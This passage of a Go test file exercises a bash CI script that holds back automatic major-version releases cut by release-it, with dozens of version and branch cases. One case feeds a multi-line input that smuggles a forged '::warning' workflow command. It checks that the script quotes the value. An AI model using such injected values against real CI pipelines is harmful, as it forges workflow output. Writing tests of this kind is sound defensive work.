package ciguard

import (
	"os/exec"
	"strings"
	"testing"
)

// The major hold's verdict, run the way version.yml runs it: the shipped
// script over the facts the step gathers from the tree release-it is about to
// release.
//
// Why it is worth a harness (#3550): this verdict is the only thing standing
// between one merged `feat!:` commit and an automatic v8 — release-it cuts a
// major from a single `!` commit, and an explicit dispatch increment
// overrides the recommended bump, so the auto-cut and the shipped-under-7.x
// minor are both one green-looking run away. The verdict lived nowhere before
// this; as inline workflow bash nothing in the tree could redden on it.
const majorHoldScript = "../../scripts/ci/release-major-hold.sh"

// majorHoldVerdict runs the shipped script with the given facts and returns
// the verdict, the log it wrote to stderr and its exit code.
func majorHoldVerdict(t *testing.T, facts map[string]string) (verdict, log string, code int) {
	t.Helper()
	cmd := exec.Command("bash", scriptUnderTest(t, majorHoldScript))
	cmd.Env = scriptEnv(t)
	for k, v := range facts {
		cmd.Env = append(cmd.Env, k+"="+v)
	}
	var stdout, stderr strings.Builder
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	if err := cmd.Run(); err != nil {
		exit, ok := err.(*exec.ExitError)
		if !ok {
			t.Fatalf("run %s: %v\nstderr: %s", majorHoldScript, err, stderr.String())
		}
		code = exit.ExitCode()
	}
	for _, line := range strings.Split(stdout.String(), "\n") {
		switch {
		case strings.HasPrefix(line, "verdict="):
			verdict = strings.TrimPrefix(line, "verdict=")
		case strings.TrimSpace(line) != "":
			t.Errorf("the script wrote %q to stdout — the one verdict line is all the caller appends to $GITHUB_OUTPUT, a second line becomes a step output nobody reads", line)
		}
	}
	return verdict, stderr.String(), code
}

// TestTheMajorHoldCutsAMajorOnlyOnItsExactVersion holds each rule of the
// verdict to a probe, in both directions: a major cut while the hold stood
// down ships breaking changes nobody gated, and a hold that refuses an
// ordinary patch freezes every release of main.
//
// Mutations seen red, each on its own case (one line of
// scripts/ci/release-major-hold.sh per mutation):
//
//   - the held-dispatch branch answering verdict=release instead of refusing:
//     "a dispatched minor while a major is pending" releases;
//   - `-gt` widened to `-ge`: "a dispatched minor with nothing pending"
//     (recommended 7.34.0, current 7.33.0) is refused;
//   - the numeric compare turned into a string compare: "a dispatched minor
//     under a pending 10.0.0 on 9.4.0" releases;
//   - the exact-version door removed (`input` never matching N+1.0.0):
//     "the exact 8.0.0 dispatch" is refused;
//   - the skip verdict folded into release: "an automatic release
//     over a pending major" releases instead of skipping with its notice;
//   - the release/vN input check accepting any version (the `-ne "$line"`
//     compare dropped): "the exact next major on release/v7" releases;
//   - the release/vN breaking-change refusal removed: "a dispatched patch
//     over a breaking change on release/v7" releases;
//   - the prerelease alternative restored in the input allowlist: "a
//     prerelease of the current major from main" releases;
//   - the main call of refuse_unless_above_current removed: "an older
//     major's version from main" releases;
//   - the line call of refuse_unless_above_current removed: "a lower minor
//     on release/v7" releases;
//   - number_above's length compare dropped (digit strings compared
//     lexically): "a minor of two digits above one of one digit" is refused.
//   - the input's number bound widened from eight digits to nine: "a
//     nine-digit patch from main" and "a nine-digit minor on release/v7"
//     release;
//   - the input's minor bound alone widened to sixteen digits: "a ten-digit
//     minor from main" releases;
//   - VERSION_RE admitting a leading zero: "a CURRENT with a leading zero"
//     releases 9.0.0 over 010.0.0, and "a RECOMMENDED with a leading zero"
//     releases.
func TestTheMajorHoldCutsAMajorOnlyOnItsExactVersion(t *testing.T) {
	const pending = "8.0.0" // the recommended bump over 7.33.0: a major
	for _, tc := range []struct {
		name        string
		facts       map[string]string
		wantVerdict string
		wantCode    int
		wantLog     string // substring of the stderr log; "" means nothing asserted
		forbidLog   string // substring the stderr log must not carry; "" means nothing asserted
	}{
		// Automatic runs release everything below the next major, and skip
		// green with a notice on a pending major.
		{
			name: "an automatic release with a minor recommended releases",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.34.0",
			},
			wantVerdict: "release",
		},
		{
			name: "an automatic release over a chore-only range releases",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		{
			name: "an automatic release with a patch recommended releases",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.33.1",
			},
			wantVerdict: "release",
		},
		{
			name: "an automatic release over a pending major skips green with a notice",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantVerdict: "skip",
			wantLog:     "::notice::Release held",
		},
		{
			name: "the notice names the held version and the dispatch that cuts it",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantVerdict: "skip",
			wantLog:     "8.0.0",
		},
		{
			name: "a pending major above ten is still held — the compare is numeric",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "9.4.0", "RECOMMENDED": "10.0.0",
			},
			wantVerdict: "skip",
		},
		// Dispatches: everything below the next major passes with nothing
		// pending, and only the exact N+1.0.0 cuts a major.
		{
			name: "a dispatched minor with nothing pending releases",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "minor",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.34.0",
			},
			wantVerdict: "release",
		},
		{
			name: "a blank dispatch with nothing pending releases",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		{
			name: "an explicit same-major dispatch with nothing pending releases",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.33.1",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		{
			name: "the exact next major dispatch cuts, pending or not",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": pending,
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantVerdict: "release",
		},
		{
			name: "the exact next major dispatch cuts from a quiet tree too",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": pending,
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		// Dispatches of a major that is not its exact version are refused,
		// pending or not.
		{
			name: "the word 'major' is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "major",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "a major is cut by dispatching exactly 8.0.0",
		},
		{
			name: "a skipped major (8.0.0 on 7.x) is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "9.0.0",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "a major is cut by dispatching exactly 8.0.0",
		},
		{
			name: "N+1.x.y is refused — only the exact 8.0.0 cuts",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "8.1.0",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "a major is cut by dispatching exactly 8.0.0",
		},
		{
			name: "a prerelease of the next major is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "8.0.0-rc.1",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 8.0.0-rc.1",
		},
		{
			name: "a major claim above ten is refused — the compare is numeric",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "minor",
				"CURRENT": "9.4.0", "RECOMMENDED": "10.0.0",
			},
			wantCode: 1,
			wantLog:  "ship its breaking changes under v9",
		},
		// While a major is pending, every other dispatch from main is refused.
		{
			name: "a dispatched minor while a major is pending is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "minor",
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantCode: 1,
			wantLog:  "main is held for v8: a patch or minor cut from main would ship its breaking changes under v7",
		},
		{
			name: "a dispatched patch while a major is pending is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "patch",
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantCode: 1,
			wantLog:  "Dispatch version 8.0.0 to cut the major, or release the fix from release/v7",
		},
		{
			name: "an explicit same-major dispatch while a major is pending is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.33.1",
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantCode: 1,
			wantLog:  "main is held for v8",
		},
		{
			name: "a blank dispatch while a major is pending is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantCode: 1,
			wantLog:  "received ''",
		},
		// A release/vN maintenance line ships vN fixes and never a major.
		{
			name: "a dispatched patch on release/v7 releases while main is held",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "patch",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.33.1",
			},
			wantVerdict: "release",
		},
		{
			name: "a dispatched minor on release/v7 releases",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "minor",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.34.0",
			},
			wantVerdict: "release",
		},
		{
			name: "a blank dispatch on release/v7 releases the recommended fix",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.33.1",
			},
			wantVerdict: "release",
		},
		{
			name: "an explicit v7 version on release/v7 releases",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.33.4",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		{
			name: "the exact next major on release/v7 is refused — the line never cuts a major",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": pending,
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "release/v7 ships v7.x only — received 8.0.0;",
		},
		{
			name: "the word 'major' on release/v7 is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "major",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "release/v7 never cuts a major",
		},
		{
			name: "a version of an older major on release/v7 is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "6.9.1",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "release/v7 ships v7.x only",
		},
		{
			name: "a dispatched patch over a breaking change on release/v7 is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "patch",
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantCode: 1,
			wantLog:  "release/v7 carries a breaking change",
		},
		{
			name: "a blank dispatch over a breaking change on release/v7 is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": pending,
			},
			wantCode: 1,
			wantLog:  "a maintenance line takes fixes, never a major",
		},
		{
			name: "a line above ten compares numerically",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v10", "INPUT": "patch",
				"CURRENT": "10.2.0", "RECOMMENDED": "10.2.1",
			},
			wantVerdict: "release",
		},
		{
			name: "a line whose last release belongs to another major is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "patch",
				"CURRENT": "8.0.0", "RECOMMENDED": "8.0.1",
			},
			wantCode: 1,
			wantLog:  "release/v7 ships v7.x only, but its last release is v8.0.0",
		},
		{
			name: "an automatic run on a release line is refused",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "release/v7", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.33.1",
			},
			wantCode: 1,
			wantLog:  "released by an operator's dispatch only",
		},
		{
			name: "a ref that is neither main nor release/vN is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "feature/x", "INPUT": "patch",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.33.1",
			},
			wantCode: 1,
			wantLog:  "received ref feature/x",
		},
		{
			name: "a release/ ref that is not release/vN is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v07", "INPUT": "patch",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.33.1",
			},
			wantCode: 1,
			wantLog:  "main and release/vN lines only",
		},
		// A number past bash's integer range makes `[ -ne ]` / `[ -gt ]` fail,
		// and a failing test inside an `if` reads as false: each of these
		// released before the compares became string equalities and bounds.
		{
			name: "a line number past the integer range is refused, not compared",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v9223372036854775808", "INPUT": "10.0.0",
				"CURRENT": "8.0.0", "RECOMMENDED": "8.0.1",
			},
			wantCode: 1,
			wantLog:  "main and release/vN lines only",
		},
		{
			name: "a five-digit line is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v10000", "INPUT": "patch",
				"CURRENT": "10000.0.0", "RECOMMENDED": "10000.0.1",
			},
			wantCode: 1,
			wantLog:  "main and release/vN lines only",
		},
		{
			name: "a non-ASCII digit is not a line, whatever the caller's locale",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v\uff17", "INPUT": "8.0.0",
				"CURRENT": "7.33.0", "RECOMMENDED": "", "LC_ALL": "en_US.UTF-8",
			},
			wantCode: 1,
			wantLog:  "main and release/vN lines only",
		},
		{
			name: "an explicit version past the integer range on a line is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "9223372036854775808.0.0",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 9223372036854775808.0.0",
		},
		{
			name: "an explicit version past the integer range on main is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "99999999999999999999.0.0",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.33.1",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 99999999999999999999.0.0",
		},
		{
			name: "a CURRENT past nine digits is unusable",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "9223372036854775808.0.0", "RECOMMENDED": "",
			},
			wantCode: 2,
			wantLog:  "expected a bare X.Y.Z version",
		},
		{
			name: "a multi-line input is shown quoted, never as a line of its own",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "x\n::warning title=forged::injected",
				"CURRENT": "7.33.0", "RECOMMENDED": "7.33.1",
			},
			wantCode: 1,
			wantLog:  `received $'x\n::warning title=forged::injected'`,
		},
		// The input has one set of shapes on every ref: release-it releases
		// any other text under a version no rule judges (v9.0.0 as the tag
		// vv9.0.0, `7` coerced to 7.0.0, premajor as 8.0.0-0).
		{
			name: "a v-prefixed major from main is refused, not released as vv9.0.0",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "v9.0.0",
				"CURRENT": "7.43.1", "RECOMMENDED": "7.43.2",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received v9.0.0",
		},
		{
			name: "a space-prefixed major from main is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": " 9.0.0",
				"CURRENT": "7.43.1", "RECOMMENDED": "7.43.2",
			},
			wantCode: 1,
			wantLog:  `received \ 9.0.0`,
		},
		{
			name: "premajor from main is refused — only the exact 8.0.0 cuts",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "premajor",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "received premajor",
		},
		{
			name: "a bare major number from main is refused, not coerced",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "received 7",
		},
		{
			name: "a bare line number on release/v7 is refused, not coerced to 7.0.0",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7",
		},
		{
			name: "a leading zero is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "07.44.0",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 07.44.0",
		},
		// The shape check is the only thing that keeps number_above's digit
		// compare numeric: 7.0010.0 would compare above 7.44.0 as a string of
		// four digits and release, while release-it cuts its own bump.
		{
			name: "a leading zero in the minor is refused from main",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.0010.0",
				"CURRENT": "7.44.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.0010.0",
		},
		{
			name: "a leading zero in the minor is refused on release/v7",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.044.1",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.044.1",
		},
		{
			name: "a leading zero in the patch is refused from main",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.44.0010",
				"CURRENT": "7.44.9", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.44.0010",
		},
		{
			name: "a leading zero in the patch is refused on release/v7",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.44.01",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.44.01",
		},
		// A prerelease tag becomes CURRENT, which no later run of the branch
		// can judge; `7.44.0-.` is no semver, and release-it releases nothing
		// over it with exit 0.
		{
			name: "a prerelease of the current major from main is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.44.0-rc.1",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "received 7.44.0-rc.1",
		},
		{
			name: "a prerelease on release/v7 is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.44.0-rc.1",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "received 7.44.0-rc.1",
		},
		{
			name: "a non-semver prerelease shape is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.44.0-.",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "received 7.44.0-.",
		},
		// An explicit version is cut above CURRENT: release-it releases any
		// valid version, and a lower one becomes the branch's last tag, the
		// base of every later bump.
		{
			name: "an older major's version from main is refused and names its line",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.44.1",
				"CURRENT": "8.0.0", "RECOMMENDED": "8.0.1",
			},
			wantCode: 1,
			wantLog:  "v7.x ships from release/v7, never from main, which released v8.0.0",
		},
		{
			name: "an older major's version from main with nothing recommended is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.44.1",
				"CURRENT": "8.0.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "dispatch with ref release/v7",
		},
		{
			name: "a major-0 version from main is refused without naming a line the ref input refuses",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "0.1.0",
				"CURRENT": "7.44.0", "RECOMMENDED": "",
			},
			wantCode:  1,
			wantLog:   "v0.x has no release line and never ships from main, which released v7.44.0; received 0.1.0",
			forbidLog: "release/v0",
		},
		{
			name: "a lower minor on release/v7 is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.10.5",
				"CURRENT": "7.44.3", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "an explicit version is cut above the last release v7.44.3 of release/v7 — received 7.10.5",
		},
		{
			name: "the current version itself from main is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.43.1",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "above the last release v7.43.1 of main",
		},
		{
			name: "a lower patch of the current minor from main is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.43.0",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "above the last release v7.43.1 of main",
		},
		{
			name: "a lower minor with a higher patch from main is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.42.9",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "above the last release v7.43.1 of main",
		},
		{
			name: "a higher minor with a lower patch from main releases",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.44.0",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		{
			name: "a minor of two digits above one of one digit releases — the compare is numeric",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.10.0",
				"CURRENT": "7.9.5", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		// Each input number is bounded one digit below CURRENT's nine: a
		// ten-digit patch is a valid semver release-it tags, and a nine-digit
		// 999999999 is bumped by release-it to 1000000000; either becomes a
		// CURRENT or RECOMMENDED every later run of the branch answers with
		// exit 2. Past sixteen digits release-it cuts its recommended bump
		// instead of the input.
		{
			name: "a ten-digit patch from main is refused — its tag would be an unusable CURRENT",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.44.1234567890",
				"CURRENT": "7.44.0", "RECOMMENDED": "7.44.1",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.44.1234567890",
		},
		{
			name: "a ten-digit patch on release/v7 is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.44.1234567890",
				"CURRENT": "7.44.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.44.1234567890",
		},
		{
			name: "a minor past the integer range is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.99999999999999999999.0",
				"CURRENT": "7.43.1", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.99999999999999999999.0",
		},
		{
			name: "a ten-digit minor from main is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.1234567890.0",
				"CURRENT": "7.44.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.1234567890.0",
		},
		{
			name: "a ten-digit major from main is refused by its shape",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "1234567890.0.0",
				"CURRENT": "7.44.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 1234567890.0.0",
		},
		{
			name: "a nine-digit patch from main is refused — release-it's next bump of it is ten digits",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "7.44.999999999",
				"CURRENT": "7.44.0", "RECOMMENDED": "7.44.1",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.44.999999999",
		},
		{
			name: "a nine-digit minor on release/v7 is refused",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.999999999.0",
				"CURRENT": "7.44.0", "RECOMMENDED": "",
			},
			wantCode: 1,
			wantLog:  "the version input is patch, minor or an explicit X.Y.Z version (numbers of at most eight digits, no leading zero) — received 7.999999999.0",
		},
		{
			name: "an eight-digit patch above CURRENT releases",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.44.99999999",
				"CURRENT": "7.44.0", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		{
			name: "the nine-digit bump of an eight-digit release is judged",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.44.99999999", "RECOMMENDED": "7.44.100000000",
			},
			wantVerdict: "release",
		},
		// The same headroom on the minor: an eight-digit minor is a valid
		// input, and release-it's next feat bump makes it nine digits.
		{
			name: "the nine-digit minor bump of an eight-digit minor is judged",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.99999999.0", "RECOMMENDED": "7.100000000.0",
			},
			wantVerdict: "release",
		},
		{
			name: "a CURRENT with a leading zero in the patch is unusable",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "patch",
				"CURRENT": "7.44.01", "RECOMMENDED": "",
			},
			wantCode: 2,
			wantLog:  "CURRENT is 7.44.01, expected a bare X.Y.Z version",
		},
		// A leading zero is no canonical version: `$(( ))` would read it as
		// octal, so CURRENT 010.0.0 would make 9.0.0 the next major.
		{
			name: "a CURRENT with a leading zero is unusable, never read as octal",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "main", "INPUT": "9.0.0",
				"CURRENT": "010.0.0", "RECOMMENDED": "",
			},
			wantCode: 2,
			wantLog:  "CURRENT is 010.0.0, expected a bare X.Y.Z version",
		},
		{
			name: "a RECOMMENDED with a leading zero is unusable",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.44.0", "RECOMMENDED": "7.044.1",
			},
			wantCode: 2,
			wantLog:  "RECOMMENDED is 7.044.1, expected a bare X.Y.Z version or empty",
		},
		{
			name: "a higher patch on release/v7 releases",
			facts: map[string]string{
				"EVENT": "workflow_dispatch", "REF": "release/v7", "INPUT": "7.44.4",
				"CURRENT": "7.44.3", "RECOMMENDED": "",
			},
			wantVerdict: "release",
		},
		// A multi-line fact is no version, whatever one of its lines says.
		{
			name: "a multi-line RECOMMENDED is unusable, never compared",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.43.1", "RECOMMENDED": "npm warn x\n8.0.0",
			},
			wantCode: 2,
			wantLog:  `RECOMMENDED is $'npm warn x\n8.0.0'`,
		},
		{
			name: "a multi-line CURRENT is unusable",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "npm warn x\n7.43.1", "RECOMMENDED": "",
			},
			wantCode: 2,
			wantLog:  `CURRENT is $'npm warn x\n7.43.1'`,
		},
		// Facts that cannot support a verdict are refused, not guessed.
		{
			name:        "an unknown event is refused",
			facts:       map[string]string{"EVENT": "push", "REF": "main", "CURRENT": "7.33.0"},
			wantCode:    2,
			wantLog:     "release-major-hold: EVENT is 'push'",
			wantVerdict: "",
		},
		{
			name:        "a missing ref is refused",
			facts:       map[string]string{"EVENT": "workflow_dispatch", "REF": "", "CURRENT": "7.33.0"},
			wantCode:    2,
			wantLog:     "REF is empty",
			wantVerdict: "",
		},
		{
			name:        "a CURRENT that is not a bare X.Y.Z is refused",
			facts:       map[string]string{"EVENT": "workflow_run", "REF": "main", "CURRENT": "v7.33.0"},
			wantCode:    2,
			wantLog:     "CURRENT is v7.33.0,",
			wantVerdict: "",
		},
		{
			name: "a RECOMMENDED that is not a bare X.Y.Z is refused",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "",
				"CURRENT": "7.33.0", "RECOMMENDED": "8.0.0-rc.1",
			},
			wantCode:    2,
			wantLog:     "RECOMMENDED is 8.0.0-rc.1,",
			wantVerdict: "",
		},
		{
			name: "an automatic event carrying a version input is refused",
			facts: map[string]string{
				"EVENT": "workflow_run", "REF": "main", "INPUT": "minor",
				"CURRENT": "7.33.0", "RECOMMENDED": "",
			},
			wantCode:    2,
			wantLog:     "carries no version input",
			wantVerdict: "",
		},
	} {
